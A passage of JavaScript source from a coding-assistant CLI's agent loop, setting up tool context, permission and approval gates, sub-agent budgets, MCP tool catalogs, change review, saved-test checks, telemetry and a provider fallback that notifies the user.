  let savedTestChangesPending = false;
  let hasUnfinishedTaskChecklist = false;
  let taskContinuationBlocked = false;
  let lastTaskContinuationEpoch = -1;
  // Headless outer turns share this object; a new user turn gets a fresh one.
  const changeReviewState = options._changeReviewState || { requested: false };
  let independentReviewContext = null;
  let independentReviewSetupError = null;
  const appendMessages = (...entries) => {
    // Keep complete review tool groups in both the durable conversation and a
    // separate request journal. Canonical compaction cannot restore author
    // rationale to this journal or remove its current file observations.
    independentReviewContext?.record(...entries);
    messages.push(...entries);
  };
  const recordTaskProgress = (...args) => {
    const advanced = taskProgressTracker.record(...args);
    if (taskProgressTracker !== hostTaskProgressTracker) {
      hostTaskProgressTracker.record(...args);
    }
    return advanced;
  };
  const observeTaskChecklist = (tool, result) => {
    if (tool === "todo_write" && result?.success === true) {
      const { in_progress: active, pending } = result.summary || {};
      hasUnfinishedTaskChecklist = active > 0 || pending > 0;
    }
    if (
      buildPermissionDecision({ tool, result })?.decision === "deny" ||
      (tool === "ask_user_question" &&
        (result?.error || result?.status === "pending" || result?.skipped))
    ) {
      taskContinuationBlocked = true;
    }
  };
  const recordSubtreeMutation = (tool, args, result) => {
    if (!GUARDED_FILE_MUTATION_TOOLS.has(tool)) return;
    if (!args || typeof args !== "object" || Array.isArray(args)) return;
    // Invalid tool arguments/results must retain their existing error path;
    // bookkeeping must not introduce a new exception or completion verdict.
    const requestedPaths = fileMutationPaths(tool, args);
    if (
      !requestedPaths.length ||
      requestedPaths.some((target) => typeof target !== "string")
    )
      return;
    const targets = [
      ...new Set(
        requestedPaths.map((target) =>
          path.resolve(options.cwd || process.cwd(), target),
        ),
      ),
    ].sort();
    // These tools are alternative ways to deliver content to the same target.
    // A successful explicit replacement must settle a deferred edit (and vice
    // versa); move/delete/notebook effects retain their distinct obligations.
    const effect = ["write_file", "edit_file", "edit_file_hashed"].includes(
      tool,
    )
      ? "file-content"
      : tool;
    const key = JSON.stringify([effect, targets]);
    if (
      result?.policy?.via === "subtree-instructions" &&
      result.policy.decision === "deferred" &&
      result.mutationPerformed === false
    ) {
      pendingSubtreeMutations.set(key, { tool, targets });
    } else if (
      result &&
      !result.error &&
      result.success === true &&
      result.isError !== true &&
      result.policy?.decision !== "deny" &&
      result.policy?.decision !== "deferred" &&
      result.mutationPerformed !== false
    ) {
      pendingSubtreeMutations.delete(key);
      if (effect === "file-content") {
        hasFileContentChanges = true;
        savedTestChangesPending = options.checkSavedTests === true;
      }
    }
  };
  const signal = options.signal || null;
  const workflowEffectId = _normalizeWorkflowEffectId(options.workflowEffectId);
  // Optional OpenTelemetry recorder (TelemetryRecorder). When present, the loop
  // emits model/tool/retry spans + a per-run counter; when absent, zero cost.
  const recorder = options.recorder || null;
  // Phase 5 run bookends — a stable runId lets envelope subscribers correlate
  // every tool_call / tool_result / message / ended event back to one run.
  // Minted BEFORE the tool context so hook envelopes can carry it as trace_id.
  const runId =
    options.runId ||
    `run-${Date.now()}-${Math.random().toString(36).slice(2, 8)}`;
  let automaticCompactionSettlementBlocked = false;
  let workflowChildEffectSequence = 0;

  const fileMutationScope = normalizeExactFileMutationScope(
    options.fileMutationScope,
    { cwd: options.cwd || process.cwd() },
  );
  const hermeticExecution = options.hermeticExecution === true;
  const usesTaskChecklist =
    currentUserTask &&
    !hermeticExecution &&
    !workflowEffectId &&
    !hasFormalBudgetProviderScope() &&
    !options.subAgentDepth &&
    options.permissionMode !== "plan" &&
    options.subAgentContract?.permissionMode !== "plan";
  // The callback runs only after the loop has captured its effective tools.
  const checkExports = async (path, requested) => {
    if (
      options.checkSavedTestExports === false ||
      process.env.CC_SAVED_TEST_EXPORTS === "0"
    )
      return { reason: "disabled" };
    if (
      !toolContext.effectiveAllowedToolNames.includes("read_file") ||
      toolContext.reviewSnapshotRead ||
      options.shouldYieldToUser?.() === true
    )
      return null;
    try {
      const result = await executeTool(
        "read_file",
        { path },
        {
          ...toolContext,
          toolCallId: `saved-import-${randomUUID()}`,
          candidateExportCheck: { path, requested },
        },
      );
      return result?.error ? null : result?.candidateExports;
    } catch {
      throwIfAborted(signal);
      return null;
    }
  };
  const nativeDeliveryRecovery = await createNativeDeliveryRecovery(
    options,
    process.env,
    checkExports,
  );
  const deliveryBefore =
    nativeDeliveryRecovery?.before ?? options.deliveryCheckpointSnapshot;
  const deliveryCheckpoint =
    nativeDeliveryRecovery?.checkpoint ||
    (options.deliveryCheckpointSnapshot
      ? createDeliveryCheckpoint(
          options.cwd || process.cwd(),
          options.deliveryCheckpointSnapshot,
          signal,
        )
      : null);
  if (nativeDeliveryRecovery)
    yield {
      type: "native-delivery-recovery",
      kind: "policy-configured",
      policy: nativeDeliveryRecovery.policy,
      ...(nativeDeliveryRecovery.physicalState
        ? {
            requestBudget: nativeDeliveryRecovery.physicalState(
              budget.remaining(),
            ),
          }
        : {}),
    };
  if (options.reviewChanges === true && hermeticExecution) {
    if (changeReviewState.independentReviewPending === true) {
      const error = new Error(
        "An interrupted independent review cannot resume from author history; the task remains incomplete.",
      );
      error.code = "CC_CHANGE_REVIEW_RECONSTRUCTION_REQUIRED";
      throw error;
    }
    try {
      independentReviewContext = new CodingChangeReviewContext(messages);
    } catch (error) {
      // An explanation without writes still keeps its old behavior. If a
      // mutation later arms review, stop before an extra call rather than
      // silently falling back to the author's summarized context.
      independentReviewSetupError = error;
    }
  }
  if (
    fileMutationScope &&
    (options.exactToolNames !== true || !hermeticExecution)
  ) {
    throw new Error(
      "exact file mutation scope requires exactToolNames=true and hermeticExecution=true",
    );
  }

  const mcpToolCatalog = hermeticExecution
    ? null
    : captureMcpToolCatalog(options.mcpToolCatalog);
  const loopMcpCatalog = mcpToolCatalog
    ? projectMcpToolCatalog(mcpToolCatalog, (snapshot) =>
        restrictMcpToolCatalog(
          snapshot,
          getEffectiveToolDefinitions(
            mergeMcpToolCatalog(options, snapshot, mcpToolCatalog),
          ).map((tool) => tool.function.name),
        ),
      )
    : null;
  let currentMcpSnapshot = readMcpToolCatalog(loopMcpCatalog);
  let effectiveToolOptions = hermeticExecution
    ? {
        ...options,
        fileMutationScope,
        hostManagedToolPolicy: null,
        hostManagedToolPolicyAuthority: null,
        extraToolDefinitions: [],
      }
    : currentMcpSnapshot
      ? mergeMcpToolCatalog(options, currentMcpSnapshot, mcpToolCatalog)
      : options;
  let effectiveAllowedToolNames = Object.freeze(
    getEffectiveToolDefinitions(effectiveToolOptions).map(
      (tool) => tool.function.name,
    ),
  );
  const startupToolNames = new Set(effectiveAllowedToolNames);
  if (
    fileMutationScope &&
    effectiveAllowedToolNames.some(
      (name) => !EXACT_FILE_MUTATION_SCOPE_TOOL_NAMES.has(name),
    )
  ) {
    throw new Error(
      "exact file mutation scope contains a tool outside the hermetic file-tool ceiling",
    );
  }
  const mcpCallLedger =
    options.mcpCallLedger ||
    createMcpCallLedger({ sink: options.mcpLedgerSink || null });
  const mcpConflictScheduler =
    options.mcpConflictScheduler || createMcpConflictScheduler();

  const toolContext = {
    readFileCache: new Map(),
    hookDb: hermeticExecution ? null : options.hookDb || null,
    skillLoader:
      options.skillLoader ||
      (options.skillRuntimeAdmission || options.skillRuntimeAdmissionRequired
        ? new CLISkillLoader(captureSkillRuntimeDependencies(options))
        : _defaultSkillLoader),
    skillOutcomeIndex: options.skillOutcomeIndex,
    skillVectorAuthority: options.skillVectorAuthority,
    skillDecisionRuntime:
      options.skillDecisionRuntime == null
        ? null
        : captureSkillDecisionRuntime(options.skillDecisionRuntime),
    skillRuntimeAdmission: options.skillRuntimeAdmission,
    skillRuntimeAdmissionRequired: options.skillRuntimeAdmissionRequired,
    skillRetrievalRevocationReader: options.skillRetrievalRevocationReader,
    // Hook-envelope tracing (P2 unified event bus): every settings-hook payload
    // fired during this run carries trace_id = this run's id; a spawned child
    // loop carries parent_id = the spawning run's id (threaded by
    // spawn_sub_agent via hookParentTraceId), so a subagent's hook events
    // correlate back to the parent trace. Null parent at the top level.
    hookTraceId: runId,
    hookParentId: options.hookParentTraceId || null,
    // Contract-driven skill allow-list (subagent capability INTERSECT). null =
    // unrestricted; [] = none; a list restricts run_skill/list_skills to those
    // ids/dirNames. Set by the spawn path from the resolved subagent contract.
    skillAllowlist: options.skillAllowlist ?? null,
    effectiveAllowedToolNames,
    fileMutationScope,
    reviewSnapshotRead: options.reviewSnapshotRead,
    hermeticExecution,
    cwd: options.cwd || process.cwd(),
    planManager: options.planManager || null,
    sessionId: options.sessionId || null,
    // One agentLoop invocation represents one user turn even when it performs
    // several model/tool iterations. Hosts may supply their persisted turn id;
    // otherwise the run id is the stable in-process binding.
    turnId: options.turnId || runId,
    hostManagedToolPolicy: hermeticExecution
      ? null
      : options.hostManagedToolPolicy || null,
    hostManagedToolPolicyAuthority: hermeticExecution
      ? null
      : captureHostToolPolicyAuthority(options.hostManagedToolPolicyAuthority),
    externalToolDescriptors: hermeticExecution
      ? null
      : options.externalToolDescriptors || null,
    externalToolExecutors: hermeticExecution
      ? null
      : options.externalToolExecutors || null,
    // Optional session-level Extension Tier gate. Hosts that can provide
    // capability/policy/permission/budget/UI signals opt in with
    // { enforce: true }; omitting it preserves the CLI's existing per-call
    // permission pipeline for backwards compatibility.
    toolAdmission: hermeticExecution ? null : options.toolAdmission || null,
    unattendedActionPolicy: hermeticExecution
      ? null
      : options.unattendedActionPolicy || null,
    // MCP tool DEFINITIONS the LLM sees (mcp__server__tool). Threaded here so a
    // spawn can inherit the parent's MCP tools into the child (filtered by the
    // contract's mcpServers allow-list). Otherwise consumed only at agentLoop.
    extraToolDefinitions: hermeticExecution
      ? null
      : options.extraToolDefinitions || null,
    mcpClient: hermeticExecution ? null : options.mcpClient || null,
    mcpToolCatalog: loopMcpCatalog,
    mcpCatalogBinding: loopMcpCatalog
      ? { authority: loopMcpCatalog, snapshot: currentMcpSnapshot }
      : null,
    mcpHostClient: hermeticExecution
      ? null
      : options.mcpHostClient || options.mcpClient || null,
    mcpCallLedger,
    mcpConflictScheduler,
    mcpDispatchAdmission: hermeticExecution
      ? null
      : options.mcpDispatchAdmission || null,
    workflowEffectId,
    // A loop-local identity prevents one session's lazy instruction commits
    // from suppressing first-access delivery in another session at the same
    // cwd. Hosts may inject a stable identity across resumed turns.
    subtreeInstructionScope:
      options.subtreeInstructionScope || options.sessionId || Symbol(runId),
    // Parent memory source — a spawn can inherit the parent's hierarchical
    // memory DB into the child ONLY when the resolved contract grants memory
    // (context:fork from a memory-bearing parent, or explicit memory:true).
    // Read off this loop's context engine (REPL sets one with db+permanentMemory).
    memoryDb: options.contextEngine?.db ?? options.db ?? null,
    permanentMemory:
      options.contextEngine?.permanentMemory ?? options.permanentMemory ?? null,
    // Parent LLM config — forwarded to spawn_sub_agent so a delegated subagent
    // inherits the provider/key and can override just the model (cc agents `model:`).
    evolutionIngress,
    llmOptions: {
      ...(evolutionIngress === null ? {} : { evolutionIngress }),
      provider: options.provider || null,
      model: options.model || null,
      baseUrl: options.baseUrl || null,
      apiKey: options.apiKey || null,
      modelDecision: options.modelDecision || null,
      onModelDecision: options.onModelDecision,
      decisionTaskId: options.agentId || options.sessionId || runId,
      ...(typeof options.onUsageBoundary === "function"
        ? { onUsageBoundary: options.onUsageBoundary }
        : {}),
      ...(typeof options.onUsageSettlement === "function"
        ? { onUsageSettlement: options.onUsageSettlement }
        : {}),
      ...(typeof options.onProviderReceipt === "function"
        ? { onProviderReceipt: options.onProviderReceipt }
        : {}),
      ...(typeof options.onStreamRetry === "function"
        ? { onStreamRetry: options.onStreamRetry }
        : {}),
      ...(typeof options.onToolCallBoundary === "function"
        ? { onToolCallBoundary: options.onToolCallBoundary }
        : {}),
      ...(typeof options.onToolCallSettlement === "function"
        ? { onToolCallSettlement: options.onToolCallSettlement }
        : {}),
      ...(options.strictUsageTelemetry === true
        ? { strictUsageTelemetry: true }
        : {}),
    },
    strictUsageTelemetry: options.strictUsageTelemetry === true,
    onUsageBoundary: options.onUsageBoundary || null,
    onUsageSettlement: options.onUsageSettlement || null,
    onProviderReceipt: options.onProviderReceipt || null,
    onToolCallBoundary: options.onToolCallBoundary || null,
    onToolCallSettlement: options.onToolCallSettlement || null,
    parentMessages: messages, // pass parent messages for sub-agent auto-condensation
    interaction: options.interaction || null,
    shellPolicyOverrides: options.shellPolicyOverrides || null,
    // autoMode.classifyAllShell (Claude-Code 2.1.193): when true, the built-in
    // verification allowlist (npm test / rg / …) is classified through the
    // ApprovalGate instead of fast-pathed, so no shell command auto-runs.
    classifyAllShell: options.classifyAllShell || false,
    // Persistent stream hosts must not block their own session-lease heartbeat
    // while a foreground shell command (notably a networked git push) runs.
    nonBlockingShell: options.nonBlockingShell === true,
    approvalGate: hermeticExecution ? null : options.approvalGate || null,
    shellConfirm: hermeticExecution ? null : options.shellConfirm || null,
    // Interactive sessions (the REPL) set this so run_code is gated through the
    // ApprovalGate like run_shell — a human can approve. Headless leaves it
    // false so run_code keeps its existing per-permission-mode behavior.
    interactiveApproval: options.interactiveApproval || false,
    additionalDirectories: hermeticExecution
      ? null
      : options.additionalDirectories || null,
    sandbox: options.sandbox || null,
    permissionRules: hermeticExecution ? null : options.permissionRules || null,
    permissionRulesProvider: hermeticExecution
      ? null
      : options.permissionRulesProvider || null,
    permissionConfirm: hermeticExecution
      ? null
      : options.permissionConfirm || null,
    settingsHooks: hermeticExecution ? null : options.settingsHooks || null,
    // Async-hook supervisor (REPL-owned): lets PostToolUse `async:true` hooks
    // run fire-and-forget instead of blocking the tool loop. Optional — when
    // absent, async PostToolUse hooks are simply skipped (never run sync).
    hookSupervisor: hermeticExecution ? null : options.hookSupervisor || null,
    autoCheckpoint: options.autoCheckpoint || false,
    checkpointSession:
      options.checkpointSession || options.sessionId || "agent",
    managedCheckpoint: options.managedCheckpoint === true,
    managedCheckpointStateDir: options.managedCheckpointStateDir || null,
    managedCheckpointExclusions: Array.isArray(
      options.managedCheckpointExclusions,
    )
      ? [...options.managedCheckpointExclusions]
      : [],
    // Sub-agent nesting level (0 = main loop); spawn_sub_agent caps at
    // MAX_SUB_AGENT_DEPTH using this.
    subAgentDepth: options.subAgentDepth || 0,
    // Shared TOTAL-sub-agent counter for the whole run. Reuse the parent's
    // instance (passed by reference) so every nested level draws from one pool;
    // the main loop seeds it. Bounds breadth, complementing the depth cap.
    subAgentBudget: options.subAgentBudget || {
      spawned: 0,
      max: MAX_SUB_AGENTS_PER_RUN,
    },
    // Optional local adapter for a host-created SessionResourceBudget. The
    // CLI root does not create one yet; when supplied, every nested child sees
    // the same object and cannot reset concurrency/spawn/depth totals.
    sessionBudget: options.sessionBudget || null,
    // Share bounded WebFetch cache and renderer/tool/event admission across
    // the main loop and every nested subagent. A host can tighten these limits
    // by supplying its own budget; otherwise the conservative defaults apply.
    hostResourceBudget,
    taskProgressTracker,
    // This loop's EFFECTIVE subagent contract (set when this loop IS a spawned
    // sub-agent). Threaded so a nested spawn_sub_agent sees it as the parent
    // ceiling (tighten-only). null at the top level (no ceiling).
    subAgentContract: options.subAgentContract || null,
    // Abort signal — forwarded to background sub-agents so cancelling the
    // parent run also cancels children still running detached.
    signal,
    // Background sub-agents spawned THIS loop (spawn_sub_agent background:true).
    // id → { id, role, task, promise, settled, outcome }. Results are drained
    // into `messages` before each LLM call; the loop refuses to finish while
    // any are still running (it waits, injects, and gives the model one more
    // turn) so a background result can never be silently lost.
    backgroundSubAgents: new Map(),
    // A background child reports strict observer failure synchronously here,
    // before its promise rejection necessarily reaches the entry's `settled`
    // continuation. Provider/tool admission fences consult this latch directly.
    backgroundUsageFailureState: { error: null },
    // 用量归因: per-run sink for child-loop (spawn_sub_agent / isolated
    // run_skill) token usage. Child loops consume their own generator events,
    // so their real usage never reaches this loop's consumers — the spawn
    // wiring pushes it here and the loop drains it at iteration boundaries as
    // `token-usage` events carrying an `attribution` frame. Callers may pass
    // their own array to observe it directly.
    subAgentUsageSink: Array.isArray(options.subAgentUsageSink)
      ? options.subAgentUsageSink
      : [],
  };
  const backgroundSubAgents = toolContext.backgroundSubAgents;
  const backgroundUsageFailureState = toolContext.backgroundUsageFailureState;
  const subAgentUsageSink = toolContext.subAgentUsageSink;
  const lifecycleHookEmitter = hermeticExecution ? () => {} : emitHooksV2Event;

  throwIfAborted(signal);

  // ── Slot-filling phase ──────────────────────────────────────────────
  // Before calling the LLM, check if the user's message matches a known
  // intent with missing required parameters. If so, interactively fill them
  // and append the gathered context to the user message.
  if (!hermeticExecution && options.slotFiller && options.interaction) {
    const lastUserMsg = [...messages].reverse().find((m) => m.role === "user");
    if (lastUserMsg) {
      try {
        const { CLISlotFiller } = await import("../lib/slot-filler.js");
        const intent = CLISlotFiller.detectIntent(lastUserMsg.content);

        if (intent) {
          const requiredSlots = CLISlotFiller.getSlotDefinitions(
            intent.type,
          ).required;
          const missingSlots = requiredSlots.filter((s) => !intent.entities[s]);

          if (missingSlots.length > 0) {
            const result = await options.slotFiller.fillSlots(intent, {
              cwd: options.cwd || process.cwd(),
            });

            // Yield slot-filling events for each filled slot
            for (const slot of result.filledSlots) {
              yield {
                type: "slot-filling",
                slot,
                question: `Filled "${slot}" = "${result.entities[slot]}"`,
              };
            }

            // Append gathered context to the user message so the LLM has full info
            if (result.filledSlots.length > 0) {
              const contextParts = Object.entries(result.entities)
                .filter(([, v]) => v)
                .map(([k, v]) => `${k}: ${v}`);
              lastUserMsg.content += `\n\n[Context — user provided: ${contextParts.join(", ")}]`;
            }
          }
        }
      } catch (error) {
        if (isAbortError(error) || signal?.aborted) {
          throw error;
        }
        // Slot-filling failure is non-critical — proceed to LLM
      }
    }
  }

  // llmCall was captured before startup awaits. With evolution ingress, only
  // a factory-owned canonical fallback bound to this Run may replace it.

  // Runnable-first auth recovery: if the resolved provider's key is missing /
  // wrong / expired, self-heal to a provider we can actually run (endpoint-
  // inferred, then env-keyed) instead of failing the turn. Opt out with
  // `runnableProviderFallback: false`. Transparent on the happy path.
  // A runnable fallback may perform an additional (and cross-provider) model
  // attempt inside one logical `llmCall`, where this generator cannot durably
  // bracket each transport attempt. Strict call-ledger sessions therefore
  // disable that recovery path and surface the configured provider's failure
  // as unknown. A workflow-bound request does the same: a hidden fallback
  // would be a second physical provider attempt under one durable effect.
  // Legacy sessions keep the existing self-healing behavior.
  let configuredToolLlm = toolContext.llmOptions;
  const hasCustomCompaction =
    typeof options.compactionLlmQuery === "function" ||
    Object.hasOwn(options, "_autoCompactor");
  let compactionOptions = options;
  let lastModelDecision = null;
  const reportModelDecision = (decision) => {
    if (typeof options.onModelDecision !== "function" || !decision) return;
    const fingerprint = JSON.stringify(decision);
    if (lastModelDecision === fingerprint) return;
    lastModelDecision = fingerprint;
    try {
      options.onModelDecision(
        modelDecisionTaskEvent(
          options.agentId || options.sessionId || runId,
          decision,
          options.parentAgentId,
        ),
      );
    } catch {
      // A model decision receipt is observational.
    }
  };
  reportModelDecision(options.modelDecision);

  const notifyProviderFallback = (info) => {
    if (recorder && info.reason !== "lk-model-suggestion")
      recorder.counter("agent.model.fallback", 1, { reason: info.reason });
    try {
      if (typeof options.onProviderFallback === "function") {
        options.onProviderFallback(info);
      } else {
        process.stderr.write(`\x1b[33m[provider] ${info.message}\x1b[0m\n`);
      }
    } catch {
      // A notice must not affect model execution.
    }
  };
  const requestedLkModel = options.model;
  const lkModelCandidates =
    !hermeticExecution && !configuredChatFn ? closestLkChatModels(options) : [];
  const canSwitchLkModel = () =>
    lkModelCandidates.length > 0 &&
    budget.hasRemaining() &&
    workflowEffectId == null &&
    !hasFormalBudgetProviderScope() &&
    !toolContext.sessionBudget &&
    options.disableTransportRetry !== true &&
    options.reviewChanges !== true &&
    options.serviceTier == null &&
    !hasImageContent(messages);

  if (
    options.runnableProviderFallback !== false &&
    options.strictUsageTelemetry !== true &&
    workflowEffectId == null
  ) {
    const { makeRunnableProviderFallback } =
      await import("../lib/runnable-provider.js");
    llmCall = makeRunnableProviderFallback(llmCall, {
      onFallback: ({ from, to, reason, fromModel, toModel }) => {
        // Switching VENDORS (or relabelling via baseUrl) must NEVER be silent —
        // a user who configured volcengine deserves to know it ran on another
        // provider/model. Build a human message and hand it to the driver's
        // visible surfacer (IDE panel → a rendered `raw` line; REPL → a yellow
        // line) when provided; otherwise fall back to a clear stderr notice.
        const message =
          reason === "env-key"
            ? `"${from}" 鉴权失败，已临时切换到不同厂商 "${to}"（请检查 ${from} 的 API key：cc config set-secret llm.apiKey）。`
            : reason === "model-mismatch"
              ? `模型 "${fromModel}" 不属于 ${from}，已改用其默认模型 "${toModel}"（用 cc config set llm.model 设置正确的 ${from} 模型）。`
              : `provider 配置与 baseUrl 不一致，已按 baseUrl 切换到 "${to}"。`;
        notifyProviderFallback({
          from,
          to,
          reason,
          fromModel,
          toModel,
          message,
        });
      },
    });
  }

  // Workflow-tracing attributes (Claude-Code 2.1.202): stamp the run id (and
  // an optional caller-provided workflow name) onto EVERY span this run emits,
  // so a collector can group one run's model/tool spans into one workflow.
  if (recorder && typeof recorder.setDefaultAttribute === "function") {
    // Normalize the unified id set (P2 observability): every id is charset-
    // sanitized + length-capped, and only these allow-listed keys are stamped,
    // so span cardinality stays bounded and no content leaks in as an id.
    const telemetryCtx = {
      "workflow.run_id": runId,
      "workflow.name": options.workflowName || undefined,
      "session.id": options.sessionId || undefined,
      "agent.id": options.agentId || undefined,
      "parent_agent.id": options.parentAgentId || undefined,
    };
    // --otlp-content opt-in (P2): only when explicitly enabled do we feed the
    // initial prompt through the redactor with includeContent — so a debugger
    // can see which prompt a span belongs to. Default OFF omits the field
    // entirely (not just redacts it), keeping default OTLP output byte-identical.
    const includeContent = options.otlpIncludeContent === true;
    if (includeContent) {
      const promptText = extractInitialPromptText(messages);
      if (promptText) telemetryCtx.prompt = promptText;
    }
    const idAttrs = buildTelemetryAttributes(telemetryCtx, { includeContent });
    for (const [k, v] of Object.entries(idAttrs)) {
      recorder.setDefaultAttribute(k, v);
    }
  }
  yield {
    type: "run-started",
    runId,
    sessionId: options.sessionId || null,
  };

  // True once a Stop hook has forced a continuation — passed to the next Stop
  // hook as `stop_hook_active` so a well-behaved hook won't block forever.
  let stopHookActive = false;
  // True once we have already re-prompted a thinking-only turn (a turn that
  // produced extended-thinking but no visible text and no tool calls). The
  // one-shot guard means a model that keeps returning empty turns completes
  // rather than looping forever (the iteration budget is the hard backstop).
  let emptyThinkingReprompted = false;
  let outputLimitRecoveryUsed = false;
  let outputLimitRecoveryPending = null;
  const newReadGuard = () =>
    new ReadFileLoopGuard({
      retainInterface:
        process.env.CC_RETAIN_INTERFACE_PAGE === "1" && !hermeticExecution,
    });
  let readFileLoopGuard = newReadGuard();
  let readTelemetry = createReadTelemetryProjection();
  let remoteReadLoopGuard = new RemoteReadLoopGuard();
  const prActionTask = isPrActionRequest(messages);
  // Keep an explicit user-requested PR close action alive even if the
  // conversation is compacted down to tool evidence. It is guidance only;
  // the ordinary execution approval remains mandatory for every close.
  const prCloseDirective = prCloseActionDirective(
    findExplicitPrCloseIntent(messages),
  );
  const explicitPrCloseActionGuard = new ExplicitPrCloseActionGuard(
    Boolean(prCloseDirective),
  );
  toolContext.readFileLoopGuard = readFileLoopGuard;
  let lastTaskProgressIntervention = null;

  // Both an author completion and the reserved review window enter the same
  // phase. Neither path manufactures an author response or adds request budget.
  const beginChangeReview = (draft = null) => {
    throwIfAborted(signal);
    if (budget.remaining() < 2)
      throw changeReviewBudgetInsufficientError(budget.remaining());
    if (independentReviewSetupError) throw independentReviewSetupError;
    changeReviewState.requested = true;
    const reviewPrompt = markRuntimeOnlySessionMessage({
      role: "user",
      content: CODING_CHANGE_REVIEW_PROMPT,
    });
    if (draft)
      appendMessages(
        markRuntimeOnlySessionMessage({
          role: "assistant",
          content: draft.content || "",
        }),
      );
    appendMessages(reviewPrompt);
    if (independentReviewContext) {
      independentReviewContext.activate(reviewPrompt);
      changeReviewState.independentReviewPending = true;
      readFileLoopGuard = newReadGuard();
      readTelemetry = createReadTelemetryProjection();
      remoteReadLoopGuard = new RemoteReadLoopGuard();
      taskProgressTracker = new TaskProgressTracker();
      toolContext.readFileLoopGuard = readFileLoopGuard;
      lastTaskProgressIntervention = null;
    }
  };

  let consecutiveDeliveryReadRounds = 0;
  let lastInspectedTestVersions;
  // Signed runs can replace the draft repeatedly. Keep preflight feedback
  // outside history and compaction, bound to the exact bytes it described.
  let draftFeedback;
  while (budget.hasRemaining()) {
    if (nativeDeliveryRecovery?.observeBudget) {
      yield* nativeDeliveryRecovery.observeBudget(budget.remaining(), {
        changed: hasFileContentChanges,
      });
    }
    if (
      options.checkSavedTests &&
      !hermeticExecution &&
      savedTestChangesPending &&
      deliveryBefore &&
      !independentReviewContext?.active
    ) {
      savedTestChangesPending = false;
      const cwd = options.cwd || process.cwd();
      const declaredTests = deliveryBefore.filter(({ path }) =>
        /\.(?:test|spec)\.[cm]?js$/u.test(path),
      );
      const receipt = await verifyDelivery(
        cwd,
        declaredTests.length ? declaredTests : null,
        { signal },
      );
      throwIfAborted(signal);
      const files =
        receipt?.files.filter(({ status }) => status === "changed") || [];
      const versions = JSON.stringify(files);
      if (files.length && versions !== lastInspectedTestVersions) {
        lastInspectedTestVersions = versions;
        const { inspectNativeCandidate } =
          await import("../lib/native-candidate-static-preflight.js");
        const inspected = [];
        const importCoverage = [];
        let issues = await inspectNativeCandidate(
          cwd,
          files,
          signal,
          inspected,
          { checkExports, importCoverage },
        );
        throwIfAborted(signal);
        const checkedPaths = new Set(inspected.map(({ path }) => path));
        const unverified = files.filter(({ path }) => !checkedPaths.has(path));
        let execution;
        let executionFeedback;
        const command = options.savedTestCommand;
        if (command && options.shouldYieldToUser?.() !== true) {
          const { summarizeSavedTestExecution, savedTestExecutionFeedback } =
            await import("../lib/saved-test-execution.js");
          const canRunShell =
            toolContext.effectiveAllowedToolNames.includes("run_shell");
          const result = canRunShell
            ? await executeTool(
                "run_shell",
                { command },
                {
                  ...toolContext,
                  toolCallId: `saved-test-${randomUUID()}`,
                  nonBlockingShell: true,
                },
              )
            : null;
          throwIfAborted(signal);
          execution = summarizeSavedTestExecution(command, result, {
            cwd,
            files,
          });
          const after = await verifyDelivery(cwd, declaredTests, { signal });
          throwIfAborted(signal);
          const current = after.files.filter(
            ({ status }) => status === "changed",
          );
          if (JSON.stringify(current) !== versions) {
            execution.status = "workspace-changed";
            execution.testScope = {
              version: 1,
              status: "workspace-changed",
              covered: [],
              missing: files.map((f) => f.path),
            };
            issues = [];
            for (const row of importCoverage) {
              if (row.status === "checked") {
                row.status = "skipped";
                row.reason = "draft-changed";
              }
            }
          } else if (importCoverage.length) {
            const { refreshImportCoverage } =
              await import("../lib/candidate-module-exports.js");
            if (!(await refreshImportCoverage(importCoverage, checkExports)))
              issues = issues.filter((issue) => !issue.dependency);
          }
          executionFeedback = savedTestExecutionFeedback(execution);
        }
        yield {
          type: "saved-test-check",
          check: "javascript-static",
          inspected,
          unverified,
          ...(importCoverage.length ? { importCoverage } : {}),
          testExecution:
            execution?.testScope?.status || execution?.status || "not-run",
          issues,
          ...(execution
            ? {
                execution: { ...execution, files },
              }
            : {}),
          firstIssue: issues[0] || null,
        };
        let warning;
        if (issues.length) {
          warning = issues
            .map(({ path, line, code, name, dependency }) => {
              const detail = dependency
                ? " No matching named export in " +
                  JSON.stringify(dependency) +
                  ". Verify the public declarations."
                : "";
              return `Saved test static check: ${path}:${line} ${code}${name ? ` (${name})` : ""}.${detail}`;
            })
            .join("\n");
          if (!execution) warning += " Tests have not run.";
        }
        if (warning || executionFeedback) {
          appendMessages(
            markRuntimeOnlySessionMessage({
              role: "user",
              content: [warning, executionFeedback].filter(Boolean).join("\n"),
            }),
          );
        }
        if (warning) yield { type: "iteration-warning", message: warning };
      }
    }
    const remainingTurns = budget.remaining();
    let deliveryState = nativeDeliveryRecovery?.physicalState?.(remainingTurns);
    const deliveryRemaining = Math.min(
      budget.remaining(),
      deliveryState?.remainingPhysicalRequests ?? Infinity,
    );
    const checkDelivery = () =>
      deliveryCheckpoint?.(
        remainingTurns,
        consecutiveDeliveryReadRounds,
        hasFileContentChanges,
      );
    // Compaction can consume physical requests. Let signed profiles take
    // their checkpoint only after that work, before selecting tools.
    let checkpoint = deliveryState ? null : await checkDelivery();
    if (nativeDeliveryRecovery)
      yield* nativeDeliveryRecovery.takeImportChecks();
    if (checkpoint) {
      appendMessages(
        markRuntimeOnlySessionMessage({
          role: "user",
          content: checkpoint.prompt,
        }),
      );
      const evidence = { ...checkpoint, ...deliveryState };
      delete evidence.prompt;
      if (nativeDeliveryRecovery)
        yield { type: "native-delivery-recovery", ...evidence };
      else
        yield {
          type: "iteration-warning",
          message:
            "The turn is nearing its budget. Save the expected deliverables.",
        };
    }
    if (loopMcpCatalog) {
      currentMcpSnapshot = readMcpToolCatalog(loopMcpCatalog);
      effectiveToolOptions = mergeMcpToolCatalog(
        options,
        currentMcpSnapshot,
        mcpToolCatalog,
      );
      effectiveAllowedToolNames = Object.freeze(
        getEffectiveToolDefinitions(effectiveToolOptions)
          .map((tool) => tool.function.name)
          .filter(
            (name) =>
              startupToolNames.has(name) ||
              currentMcpSnapshot.identities.has(name),
          ),
      );
      effectiveToolOptions = {
        ...effectiveToolOptions,
        enabledToolNames: effectiveAllowedToolNames,
        exactToolNames: true,
      };
      Object.assign(toolContext, {
        extraToolDefinitions: effectiveToolOptions.extraToolDefinitions,
        externalToolDescriptors: effectiveToolOptions.externalToolDescriptors,
        externalToolExecutors: effectiveToolOptions.externalToolExecutors,
        mcpClient: effectiveToolOptions.mcpClient,
        effectiveAllowedToolNames,
        mcpCatalogBinding: {
          authority: loopMcpCatalog,
          snapshot: currentMcpSnapshot,
        },
      });
    }
    // Yield only between complete tool batches. Keep all completed tool results
    // and settle child usage before the host accepts queued user steering.
